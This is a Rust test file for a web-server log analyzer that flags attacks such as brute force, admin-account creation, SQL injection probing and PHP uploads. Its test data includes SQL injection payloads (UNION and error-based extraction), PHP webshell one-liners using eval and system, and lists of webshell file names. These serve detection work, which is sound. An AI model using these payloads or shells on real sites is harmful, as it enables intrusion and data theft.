        assert_eq!(a("POST", "/admin_x7k2/admin/user/save/key/abc/", 302), Some(("web_admin_user_created", "Magento")));
        assert_eq!(a("POST", "/admin_x7k2/theme/design_config/save/key/abc/", 302), Some(("web_skimmer_config", "Magento")));
        assert_eq!(a("POST", "/ocs/v2.php/cloud/users", 200), Some(("web_admin_user_created", "Nextcloud")));
        assert_eq!(a("POST", "/ocs/v2.php/cloud/users/bob/groups", 200), Some(("web_admin_user_created", "Nextcloud")));
        assert_eq!(a("POST", "/settings/apps/enable", 200), Some(("web_extension_enabled", "Nextcloud")));
        assert_eq!(a("GET", "/settings/apps", 200), None);
    }

    #[test]
    fn backend_action_after_brute_force_is_critical() {
        let mut an = Analyzer::new(Arc::new(RecentPhp::default()));
        let fail = parse_line(r#"shop.example:443 203.0.113.9 - - [27/Nov/2026:10:00:00 +0100] "POST /wp-login.php HTTP/1.1" 200 4000 "-" "x""#).unwrap();
        let add = parse_line(r#"shop.example:443 203.0.113.9 - - [27/Nov/2026:10:05:00 +0100] "POST /wp-admin/user-new.php HTTP/1.1" 302 0 "-" "x""#).unwrap();
        let other = parse_line(r#"shop.example:443 198.51.100.4 - - [27/Nov/2026:10:05:00 +0100] "POST /wp-admin/user-new.php HTTP/1.1" 302 0 "-" "x""#).unwrap();
        for _ in 0..6 {
            an.feed(&fail, "a.log");
        }
        let sev = |o: Vec<Out>| o.into_iter().find_map(|o| match o { Out::Detect(d) if d.rule == "web_admin_user_created" => Some((d.severity, d.title)), _ => None });
        let (s1, t1) = sev(an.feed(&add, "a.log")).unwrap();
        assert_eq!(s1, "critical");
        assert_eq!(t1, "WordPress: new user created on shop.example");
        assert_eq!(sev(an.feed(&other, "a.log")).unwrap().0, "high");
        assert!(sev(an.feed(&other, "a.log")).is_none(), "once per hour");
    }

    /// 0.9.14: an automated SQL injection through a numeric id in the path (column counting, UNION, error-based with
    /// EXTRACTVALUE/UPDATEXML) – spaces as %20 and as `+`; column counting and boolean probing are new, the rest was
    /// already recognised by 0.9.12 and stays so
    #[test]
    fn sqli_column_counting_and_probing() {
        for t in [
            "/mobile_item/4132%20ORDER%20BY%201--%20-",
            "/mobile_item/4132+ORDER+BY+1--+-",
            "/mobile_item/4132%20ORDER%20BY%2012%23",
            "/items/4132/4133%20order%20by%205--",
            "/mobile_item/4132/**/ORDER/**/BY/**/3--+-",
            "/item?id=4132%20ORDER%20BY%2010--%20-",
            "/item?id=4132+ORDER+BY+3%23",
            "/item?cat=2&id=4132%2BORDER%2BBY%2B7%2F*",
            "/mobile_item/4132%20AND%201%3D1--%20-",
            "/mobile_item/4132+OR+2=2--+-",
            "/item?id=1%20AND%201=1--",
            "/item?id=1+or+2%3D2%23",
            "/item?id=5%20AND%203=3/*",
        ] {
            let r = line(t, 200);
            assert_eq!(attack_pattern(&r), Some("sqli"), "{t}");
            assert_eq!(attack_pattern(&line(t, 500)), Some("sqli"), "{t} (any status)");
        }
        // what 0.9.12 missed
        assert_eq!(attack_pattern_0912(&line("/mobile_item/4132%20ORDER%20BY%201--%20-", 200)), None);
        // UNION and error-based: recognised by 0.9.12 already, unchanged
        for t in [
            "/mobile_item/-11%20UNION%20ALL%20SELECT%20NULL,NULL,CONCAT(0x7176,0x71)--%20-",
            "/mobile_item/-11+UNION+ALL+SELECT+NULL,NULL,NULL--+-",
            "/mobile_item/4132%20AND%20EXTRACTVALUE(5361,CONCAT(0x7e,(SELECT%20database()),0x7e))--%20-",
            "/mobile_item/4132+AND+EXTRACTVALUE(5361,CONCAT(0x7e,(SELECT+version()),0x7e))--+-",
            "/item?id=1%20AND%20UPDATEXML(1,CONCAT(0x7e,(SELECT%20user()),0x7e),1)",
            "/item?id=1+AND+updatexml(1,concat(0x7e,(select+user())),1)",
        ] {
            assert_eq!(attack_pattern_0912(&line(t, 200)), Some("sqli"), "0.9.12 reference: {t}");
            assert_eq!(attack_pattern(&line(t, 200)), Some("sqli"), "{t}");
        }
        // ordinary URLs and free text with `--`, `order`, numbers: no hit (no bare `--` rule)
        for t in [
            "/blog/2020--2021",
            "/?sort=name&order=asc",
            "/?q=M%C3%BCller%20--%20Schreinerei",
            "/?q=M%C3%BCller+--+Schreinerei",
            "/?order_by=3",
            "/?order_by=2--",
            "/shop?orderby=date&order=desc",
            "/docs/sql/order-by-clause",
            "/?q=sorted+by+1+--+best",
            "/?q=order+by+phone+--+call+us",
            "/?q=top+10+and+more",
            "/?q=1+and+2",
            "/?q=3+or+4=5",
            "/?id=10--20",
            "/?page=2&per_page=10",
            "/events/2026-12-08--2026-12-09",
            "/?q=Order+by+12+pm",
        ] {
            assert_eq!(attack_pattern(&line(t, 200)), None, "{t}");
        }
        assert_eq!(attack_pattern(&line(&format!("/?q=M{}ller+--+Schreinerei", '\u{fc}'), 200)), None);
    }

    #[test]
    fn discover_merges_sources_once() {
        let dir = std::env::temp_dir().join(format!("weblog-disc-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let p = |n: &str| dir.join(n).to_string_lossy().into_owned();
        for n in ["a.log", "b.log", "c_access_log"] {
            std::fs::write(p(n), "").unwrap();
        }
        std::os::unix::fs::symlink(p("a.log"), p("link.log")).unwrap();
        let found = servers::Found {
            servers: vec![servers::Server { name: "apache".into(), logs: vec![p("link.log"), p("c_access_log"), p("missing.log")], ..Default::default() }],
            sites: vec![],
            ..Default::default()
        };
        let (logs, srv) = discover_from(&[p("a.log"), p("not-yet.log")], &[p("b.log")], &found);
        assert_eq!(logs, vec![p("a.log"), p("b.log"), p("c_access_log")], "manual first, the same file once, only existing files");
        assert_eq!(srv[0].logs, vec![p("a.log"), p("c_access_log")], "server logs renamed to the path kept");
        let st = status_of(&srv, |l| logs.iter().any(|x| x == l), logs.len(), 2);
        assert_eq!((st.logs, st.manual, st.servers[0].logs), (3, 2, 2));
        // cap
        let many: Vec<String> = (0..MAX_LOGS + 5).map(|i| {
            let f = p(&format!("m{i}.log"));
            std::fs::write(&f, "").unwrap();
            f
        }).collect();
        let (logs, srv) = discover_from(&many, &[], &found);
        assert_eq!(logs.len(), MAX_LOGS);
        assert!(srv[0].logs.is_empty(), "no room left");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn probe_manual_log_and_gone_tail() {
        let dir = std::env::temp_dir().join(format!("weblog-probe-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let f = dir.join("access_log");
        std::fs::write(&f, format!("{COMBINED}\nnot a log line\n{COMBINED}\n")).unwrap();
        assert_eq!(probe_log(f.to_str().unwrap()), Ok((2, 3)));
        assert!(probe_log("logs/access_log").is_err(), "relative");
        assert!(probe_log("/proc/self/status").is_err());
        assert!(probe_log(dir.join("nope").to_str().unwrap()).is_err());
        assert!(probe_log(dir.to_str().unwrap()).is_err(), "folder");
        let mut t = Tail::open(f.to_str().unwrap()).unwrap();
        assert!(t.lines().is_empty() && !t.gone);
        std::fs::remove_file(&f).unwrap();
        assert!(t.lines().is_empty() && t.gone, "log removed → look again");
        std::fs::remove_dir_all(&dir).ok();
    }
}

#[cfg(test)]
mod log_time_tests {
    use super::*;

    #[test]
    fn the_log_time_is_read_with_its_zone() {
        // the Apache documentation example: 10/Oct/2000:13:55:36 -0700 = 2000-10-10T20:55:36Z
        assert_eq!(log_time_ms(r#"127.0.0.1 - frank [10/Oct/2000:13:55:36 -0700] "GET /a.gif HTTP/1.0" 200 2326"#), 971_211_336_000);
        assert_eq!(parse_line(r#"vhost.example:443 203.0.113.5 - - [15/Nov/2026:10:00:00 +0100] "GET / HTTP/1.1" 200 5 "-" "x""#).unwrap().ts_ms, 1_794_733_200_000 - 0);
        // leap day, UTC
        assert_eq!(log_time_ms(r#"198.51.100.4 - - [29/Feb/2024:00:00:01 +0000] "GET / HTTP/1.1" 200 1"#), 1_709_164_801_000);
        // not readable: 0, never a guess
        for bad in ["", "no time here", r#"198.51.100.4 - - [xx/Foo/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1"#, r#"198.51.100.4 - - [15/Nov/2026:25:00:00 +0000] "GET / HTTP/1.1" 200 1"#, r#"198.51.100.4 - - [15/Nov/1960:10:00:00 +0000] "GET / HTTP/1.1" 200 1"#] {
            assert_eq!(log_time_ms(bad), 0, "{bad}");
        }
    }
}

/// Cost per access-log line of the pieces that run in the standard build (review M2, 0.9.20). Run by hand:
/// `cargo test --release -p tyrosd-source-weblog per_line_cost -- --ignored --nocapture`
#[cfg(test)]
mod per_line_cost {
    use super::*;
    use std::time::Instant;

    fn t<F: FnMut(&str)>(name: &str, lines: &[String], mut f: F) {
        // warm up, then three passes; the best one counts
        for l in lines.iter().take(2000) {
            f(l);
        }
        let mut best = f64::MAX;
        for _ in 0..3 {
            let s = Instant::now();
            for l in lines {
                f(l);
            }
            best = best.min(s.elapsed().as_secs_f64() * 1e6 / lines.len() as f64);
        }
        println!("{name:<42} {best:8.3} us/line");
    }

    #[test]
    #[ignore]
    fn per_line_cost() {
        let paths = ["/", "/index.php", "/wp-content/themes/x/style.css", "/shop/product-123", "/api/v1/items?id=5", "/.env", "/wp-login.php", "/robots.txt"];
        let mut plain = Vec::new();
        let mut fwd = Vec::new();
        for i in 0..20_000usize {
            let p = paths[i % paths.len()];
            let ip = format!("198.51.{}.{}", (i / 250) % 250, i % 250);
            plain.push(format!(r#"{ip} - - [15/Nov/2026:10:00:{:02} +0100] "GET {p} HTTP/1.1" 200 {} "https://example.org/" "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120 Safari/537.36""#, i % 60, 500 + i % 7000));
            fwd.push(format!(r#"{ip} - - [15/Nov/2026:10:00:{:02} +0100] "GET {p} HTTP/1.1" 200 {} "https://example.org/" "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120 Safari/537.36" "203.0.113.{}""#, i % 60, 500 + i % 7000, i % 200));
        }
        t("parse_line (combined)", &plain, |l| {
            std::hint::black_box(parse_line(l));
        });
        t("log_time_ms", &plain, |l| {
            std::hint::black_box(log_time_ms(l));
        });
        t("clientip::apply (combined, no proxy)", &plain, |l| {
            std::hint::black_box(clientip::apply(l, "198.51.100.9"));
        });
        t("clientip::apply (with XFF field, untrusted)", &fwd, |l| {
            std::hint::black_box(clientip::apply(l, "198.51.100.9"));
        });
        let reqs: Vec<Req> = plain.iter().filter_map(|l| parse_line(l)).collect();
        let n = reqs.len();
        let mut i = 0;
        let rl: Vec<String> = (0..n).map(|k| k.to_string()).collect();
        t("attack_pattern", &rl, |_| {
            i = (i + 1) % n;
            std::hint::black_box(attack_pattern(&reqs[i]));
        });
        let mut i = 0;
        t("legacy_flagged (removed from default path)", &rl, |_| {
            i = (i + 1) % n;
            std::hint::black_box(legacy_flagged(&reqs[i], &[]));
        });
        let mut i = 0;
        t("share::note", &rl, |_| {
            i = (i + 1) % n;
            share::note(&reqs[i], false);
        });
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let mut i = 0;
        t("Analyzer::feed_checked (whole, incl. catchall)", &rl, |_| {
            i = (i + 1) % n;
            std::hint::black_box(a.feed_checked(&reqs[i], "l", None));
        });
        let mut i = 0;
        t("admin_sources::endpoint_class (0.9.21)", &rl, |_| {
            i = (i + 1) % n;
            std::hint::black_box(admin_sources::endpoint_class(&reqs[i]));
        });
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let mut i = 0;
        t("catchall_observe alone", &rl, |_| {
            i = (i + 1) % n;
            std::hint::black_box(a.catchall_observe(&reqs[i], "site"));
        });
    }
}

#[cfg(test)]
mod upload_post_tests {
    use super::*;

    fn post(path: &str, ip: &str) -> Req {
        parse_line(&format!(r#"{ip} - - [15/Nov/2026:10:00:00 +0100] "POST {path} HTTP/1.1" 200 33 "-" "x""#)).unwrap()
    }

    fn severity(a: &mut Analyzer, r: &Req) -> String {
        let out = a.feed(r, "l");
        out.iter().find_map(|o| match o { Out::Detect(d) if d.rule == "web_post_php_upload_dir" => Some(d.severity.clone()), _ => None }).unwrap_or_else(|| panic!("no upload alarm in {out:?}"))
    }

    fn make(root: &std::path::Path, rel: &str, age_days: u64) {
        let p = root.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, "<?php ?>").unwrap();
        let t = std::time::SystemTime::now() - Duration::from_secs(age_days * 86400);
        std::fs::File::options().write(true).open(&p).unwrap().set_modified(t).unwrap();
    }

    #[test]
    fn unusual_names_are_found_and_plugin_scripts_are_not() {
        for p in ["/uploads/a.php", "/uploads/1.php", "/uploads/x.phtml", "/uploads/x.phar", "/uploads/logo.png.php", "/uploads/.hidden.php", "/uploads/c99.php", "/uploads/wso-2.php", "/uploads/x.pht"] {
            assert!(unusual_php_name(p).is_some(), "{p}");
        }
        // weak hints alone decide nothing
        for p in ["/uploads/a1b2c3d4e5f6.php", "/files/FileManager.php", "/tmp/cmd.php", "/files/upload.php", "/uploads/server/php/upload.php", "/uploads/mini.php"] {
            assert_eq!(unusual_php_name(p), None, "{p}");
            assert!(weak_php_name(p), "{p}");
        }
        for p in ["/wp-content/uploads/woocommerce_uploads/connector.php", "/uploads/gallery-handler.php", "/uploads/sendmail.php", "/uploads/up_load.php", "/media/catalog/import.php", "/uploads/index.php", "/uploads/quotes.php"] {
            assert_eq!(unusual_php_name(p), None, "{p}");
        }
    }

    /// Review 2026-12-19 M3: the head of the file decides, the modification time (set by the attacker) only ever adds a reason for "high"
    #[test]
    fn upload_post_looks_at_the_head_of_the_file() {
        let root = std::env::temp_dir().join(format!("upc-{}", std::process::id()));
        let w = |rel: &str, body: &str| {
            make(&root, rel, 400);
            std::fs::write(root.join(rel), body).unwrap();
            let t = std::time::SystemTime::now() - Duration::from_secs(400 * 86400);
            std::fs::File::options().write(true).open(root.join(rel)).unwrap().set_modified(t).unwrap();
        };
        w("uploads/wp-cache.php", "<?php @eval($_POST[1]);");
        w("uploads/class.php", "<?php\n$x = base64_decode ( $_REQUEST[a] ); ");
        w("uploads/config.php", "<?php\n// plugin config\nreturn [\"a\" => 1];\n$db->exec(\"select 1\"); $r = Foo::system(1); $evaluate = 1; $y = my_exec(2);");
        w("files/upload.php", "<?php\n// jQuery File Upload handler\nclass UploadHandler { function post() { return move_uploaded_file($a, $b); } }");
        w("files/upload2.php", "<?php\n// handler\n@System(\"id\");");
        let big = format!("<?php\n{}\neval($_POST[x]);", "// padding\n".repeat(600));
        w("uploads/padded.php", &big);
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.roots = vec![root.to_string_lossy().into_owned()];
        let mut sev = |p: &str, ip: &str| severity(&mut a, &post(p, ip));
        // old files (mtime 400 days: the attacker can fake that) with shell calls in the head: high
        assert_eq!(sev("/uploads/wp-cache.php", "203.0.113.21"), "high");
        assert_eq!(sev("/uploads/class.php", "203.0.113.22"), "high");
        assert_eq!(sev("/files/upload2.php", "203.0.113.23"), "high");
        // ordinary old files with a clean head (method calls, longer names, `upload` in the name): medium
        assert_eq!(sev("/uploads/config.php", "203.0.113.24"), "medium");
        assert_eq!(sev("/files/upload.php", "203.0.113.25"), "medium");
        // KNOWN LIMIT: the call sits behind the first 4 KiB
        assert_eq!(sev("/uploads/padded.php", "203.0.113.26"), "medium");
        // not a regular file: never read (a FIFO would block); unreadable head = no hint
        assert_eq!(php_content_hint(std::path::Path::new("/nonexistent/x.php")), None);
        assert_eq!(php_content_hint(&root), None);
        std::fs::remove_dir_all(&root).ok();
    }

    /// Review M1: "medium" only for an existing OLD file with an ordinary name; everything else stays "high" as in 0.9.19
    #[test]
    fn upload_post_keeps_high_unless_the_file_is_old_and_ordinary() {
        let root = std::env::temp_dir().join(format!("up-{}", std::process::id()));
        make(&root, "wp-content/uploads/plug/handler.php", 400);
        make(&root, "wp-content/uploads/plug/young.php", 3);
        make(&root, "wp-content/uploads/plug/c99.php", 400);
        make(&root, "wp-content/uploads/plug/edge.php", 14);
        let rs = vec![root.to_string_lossy().into_owned()];
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.roots = rs.clone();
        // old, ordinary name, exists: medium (a connector script)
        assert_eq!(severity(&mut a, &post("/wp-content/uploads/plug/handler.php", "203.0.113.1")), "medium");
        // young file the agent did not see being created (git deploy, missed event): high
        assert_eq!(severity(&mut a, &post("/wp-content/uploads/plug/young.php", "203.0.113.2")), "high");
        // exactly at the limit counts as old; one day less does not
        assert_eq!(severity(&mut a, &post("/wp-content/uploads/plug/edge.php", "203.0.113.3")), "medium");
        // old but a shell name: high
        assert_eq!(severity(&mut a, &post("/wp-content/uploads/plug/c99.php", "203.0.113.4")), "high");
        // file not found under any webroot: cannot be looked at: high
        assert_eq!(severity(&mut a, &post("/wp-content/uploads/plug/gone.php", "203.0.113.5")), "high");
        // webroot unknown: high
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        assert_eq!(severity(&mut b, &post("/wp-content/uploads/plug/handler.php", "203.0.113.6")), "high");
        // seen being created by the agent: high, whatever the age
        let recent = Arc::new(RecentPhp::default());
        recent.files.lock().unwrap().insert(format!("{}/wp-content/uploads/plug/handler.php", root.to_string_lossy()), (now_s(), "php-fpm".to_string()));
        let mut c = Analyzer::new(recent);
        c.roots = rs;
        assert_eq!(severity(&mut c, &post("/wp-content/uploads/plug/handler.php", "203.0.113.7")), "high");
        // the evidence says why
        let mut d = Analyzer::new(Arc::new(RecentPhp::default()));
        d.roots = vec![root.to_string_lossy().into_owned()];
        let out = d.feed(&post("/wp-content/uploads/plug/handler.php", "203.0.113.8"), "l");
        let Out::Detect(x) = &out[0] else { panic!() };
        assert!(x.detail.contains("file_check: old_file_400d"), "{}", x.detail);
        std::fs::remove_dir_all(&root).ok();
    }
}

#[cfg(test)]
mod xmlrpc_multicall_tests {
    use super::*;

    fn post(ip: &str, st: u16, size: u64, ua: &str) -> Req {
        Req { vhost: "a.lab".into(), ip: ip.into(), method: "POST".into(), path: "/xmlrpc.php".into(), query: String::new(), status: st, size, ua: ua.into(), ts_ms: 0 }
    }

    fn marks(az: &mut Analyzer, ip: &str) -> bool {
        az.probes.get(ip).is_some_and(|p| p.paths.keys().any(|k| k.starts_with("[attack:bruteforce]")))
    }

    #[test]
    fn five_mid_size_answers_count_as_a_burst_only_with_the_switch_on() {
        let mut az = Analyzer::new(Arc::new(RecentPhp::default()));
        set_xmlrpc_multicall(false);
        for _ in 0..6 {
            az.note_login_attempt(&post("203.0.113.5", 200, 2500, "python-requests"));
        }
        assert!(!marks(&mut az, "203.0.113.5"), "switch off: one attempt per request as before");
        set_xmlrpc_multicall(true);
        for i in 0..5 {
            az.note_login_attempt(&post("203.0.113.6", 200, 2500, "python-requests"));
            assert_eq!(marks(&mut az, "203.0.113.6"), i == 4, "the 5th answer within 10 minutes");
        }
        exemptions();
        set_xmlrpc_multicall(false);
    }

    /// (called by the test above: the switch is a process-wide flag, so the cases run one after the other)
    fn exemptions() {
        let mut az = Analyzer::new(Arc::new(RecentPhp::default()));
        set_xmlrpc_multicall(true);
        for _ in 0..8 {
            az.note_login_attempt(&post("203.0.113.7", 200, 2500, "Jetpack by WordPress.com"));
            az.note_login_attempt(&post("203.0.113.8", 200, 250, "x")); // fault size: the older rule's business
            az.note_login_attempt(&post("203.0.113.9", 200, 9000, "x")); // large answers: the older rule's business
        }
        assert!(!marks(&mut az, "203.0.113.7"), "management tool");
        // refused once in the window: exempt
        az.note_login_attempt(&post("203.0.113.10", 403, 300, "x"));
        for _ in 0..8 {
            az.note_login_attempt(&post("203.0.113.10", 200, 2500, "x"));
        }
        assert!(!marks(&mut az, "203.0.113.10"));
        // confirmed login: exempt
        az.legit_login.insert("203.0.113.11".into(), Instant::now());
        for _ in 0..8 {
            az.note_login_attempt(&post("203.0.113.11", 200, 2500, "x"));
        }
        assert!(!marks(&mut az, "203.0.113.11"));
        set_xmlrpc_multicall(false);
    }
}

/// 0.9.21 (learning from a customer case, 21.12.2026): admin login from a new source, through the whole analyzer with real log lines
#[cfg(test)]
mod admin_new_source_tests {
    use super::*;

    const UA_WIN: &str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0";
    const UA_MAC: &str = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36";

    fn l(ip: &str, method: &str, target: &str, status: u16, ua: &str) -> Req {
        parse_line(&format!(r#"{ip} - - [20/Dec/2026:10:00:00 +0100] "{method} {target} HTTP/1.1" {status} 1800 "https://shop.example/admin" "{ua}""#)).unwrap()
    }

    const DAY: i64 = 86_400;

    fn analyzer_after_learning() -> Analyzer {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let now = now_s();
        let mut s = admin_sources::AdminSources::new(now - 8 * DAY);
        // the regular admin was seen during the learning phase (nothing is reported then)
        assert!(s.observe("access.log", "198.51.100.10", now - 8 * DAY + 3600).is_none());
        a.set_admin_sources(s);
        a
    }

    fn new_source_hits(outs: &[Out]) -> Vec<&Detection> {
        outs.iter().filter_map(|o| if let Out::Detect(d) = o { (d.rule == "admin_login_new_source").then_some(d) } else { None }).collect()
    }

    /// the two logins of 21.12.2026: Shopware admin token from two VPN exit nodes (Mac Chrome) after the regular admin (Windows Firefox)
    #[test]
    fn shopware_logins_from_two_new_sources() {
        let mut a = analyzer_after_learning();
        let o = a.feed(&l("198.51.100.10", "POST", "/api/oauth/token", 200, UA_WIN), "access.log");
        assert!(new_source_hits(&o).is_empty(), "known admin source");
        let o = a.feed(&l("203.0.113.50", "POST", "/api/oauth/token", 200, UA_MAC), "access.log");
        let h = new_source_hits(&o);
        assert_eq!(h.len(), 1);
        assert_eq!(h[0].severity, "info");
        assert!(h[0].detail.contains("Application: Shopware") && h[0].detail.contains("From: 203.0.113.50") && h[0].detail.contains("Endpoint class: api_oauth_token"), "{}", h[0].detail);
        // privacy: neither user agent nor URL nor query in the report
        assert!(!h[0].detail.contains("Mozilla") && !h[0].detail.contains("/api/oauth") && !h[0].title.contains("Mozilla"));
        let o = a.feed(&l("203.0.113.51", "POST", "/api/oauth/token", 200, UA_MAC), "access.log");
        assert_eq!(new_source_hits(&o).len(), 1);
        // the same source again: learned, silent
        let o = a.feed(&l("203.0.113.50", "POST", "/api/oauth/token", 200, UA_MAC), "access.log");
        assert!(new_source_hits(&o).is_empty());
    }

    #[test]
    fn learning_phase_never_reports() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.set_admin_sources(admin_sources::AdminSources::new(now_s() - 2 * DAY));
        let o = a.feed(&l("203.0.113.50", "POST", "/api/oauth/token", 200, UA_MAC), "access.log");
        assert!(new_source_hits(&o).is_empty());
    }

    #[test]
    fn wordpress_admin_page_from_new_source() {
        let mut a = analyzer_after_learning();
        let o = a.feed(&l("192.0.2.9", "GET", "/wp-admin/plugins.php", 200, UA_MAC), "access.log");
        let h = new_source_hits(&o);
        assert_eq!(h.len(), 1);
        assert!(h[0].detail.contains("Application: WordPress"));
        // redirect to the login (no session) is no admin request
        let o = a.feed(&l("192.0.2.10", "GET", "/wp-admin/", 302, UA_MAC), "access.log");
        assert!(new_source_hits(&o).is_empty());
    }

    /// attacker/scanner traffic (probing, failed logins, public handlers, login forms) never produces the report
    #[test]
    fn scanner_corpus_is_silent() {
        let mut a = analyzer_after_learning();
        let ip = "198.51.100.77";
        let lines: Vec<Req> = vec![
            l(ip, "POST", "/api/oauth/token", 400, UA_MAC),
            l(ip, "POST", "/api/oauth/token", 401, UA_MAC),
            l(ip, "GET", "/api/oauth/token", 404, UA_MAC),
            l(ip, "POST", "/wp-login.php", 200, UA_MAC),
            l(ip, "POST", "/wp-login.php", 302, UA_MAC),
            l(ip, "GET", "/wp-admin/", 302, UA_MAC),
            l(ip, "POST", "/wp-admin/admin-ajax.php", 200, UA_MAC),
            l(ip, "GET", "/wp-admin/load-scripts.php?c=1&load%5B%5D=jquery", 200, UA_MAC),
            l(ip, "GET", "/wp-admin/install.php", 200, UA_MAC),
            l(ip, "GET", "/administrator/index.php", 200, UA_MAC),
            l(ip, "POST", "/administrator/index.php", 303, UA_MAC),
            l(ip, "GET", "/phpmyadmin/", 200, UA_MAC),
            l(ip, "GET", "/phpmyadmin/index.php", 200, UA_MAC),
            l(ip, "GET", "/typo3/", 200, UA_MAC),
            l(ip, "GET", "/login", 200, UA_MAC),
            l(ip, "GET", "/.env", 404, UA_MAC),
            l(ip, "GET", "/xmlrpc.php", 405, UA_MAC),
            l(ip, "GET", "/index.php?id=1%20UNION%20SELECT%201", 200, UA_MAC),
            l(ip, "GET", "/admin", 404, UA_MAC),
            l(ip, "GET", "/shop/product-1", 200, UA_MAC),
        ];
        for r in &lines {
            let o = a.feed(r, "access.log");
            assert!(new_source_hits(&o).is_empty(), "{} {}", r.method, r.path);
        }
    }

    fn upload_detail(outs: &[Out]) -> Option<String> {
        outs.iter().find_map(|o| if let Out::Detect(d) = o { (d.rule == "web_code_uploaded").then(|| d.detail.clone()) } else { None })
    }

    /// 0.9.21 review H3: the upload alert carries the line "Source known" ONLY for a source with a history of strong admin requests
    #[test]
    fn upload_alert_carries_positive_evidence_only_for_known_admins() {
        let now = now_s();
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let mut s = admin_sources::AdminSources::new(now - 30 * DAY);
        for d in [20, 14, 9] {
            s.observe_req("access.log", "198.51.100.10", now - d * DAY, ("Shopware", "api_oauth_token"), 1600);
        }
        s.observe_req("access.log", "198.51.100.20", now - 3 * DAY, ("Shopware", "api_oauth_token"), 1600);
        a.set_admin_sources(s);
        let d = upload_detail(&a.feed(&l("198.51.100.10", "POST", "/api/_action/extension/upload", 204, UA_WIN), "access.log")).expect("upload alert");
        assert!(d.contains("
Source known: first seen 20 days ago, 3 admin requests"), "{d}");
        // new source, source seen only 3 days ago, never seen: no line
        for ip in ["198.51.100.20", "203.0.113.50"] {
            let d = upload_detail(&a.feed(&l(ip, "POST", "/api/_action/extension/upload", 204, UA_MAC), "access.log")).expect("upload alert");
            assert!(d.contains("Source known: first seen 3 days ago") == (ip == "198.51.100.20"), "{ip}: {d}");
        }
        // module without state (off, lost, learning): no line
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.set_admin_sources(admin_sources::AdminSources::new(now - 2 * DAY));
        let d = upload_detail(&b.feed(&l("198.51.100.10", "POST", "/api/_action/extension/upload", 204, UA_WIN), "access.log")).expect("upload alert");
        assert!(!d.contains("Source known"), "{d}");
    }
}
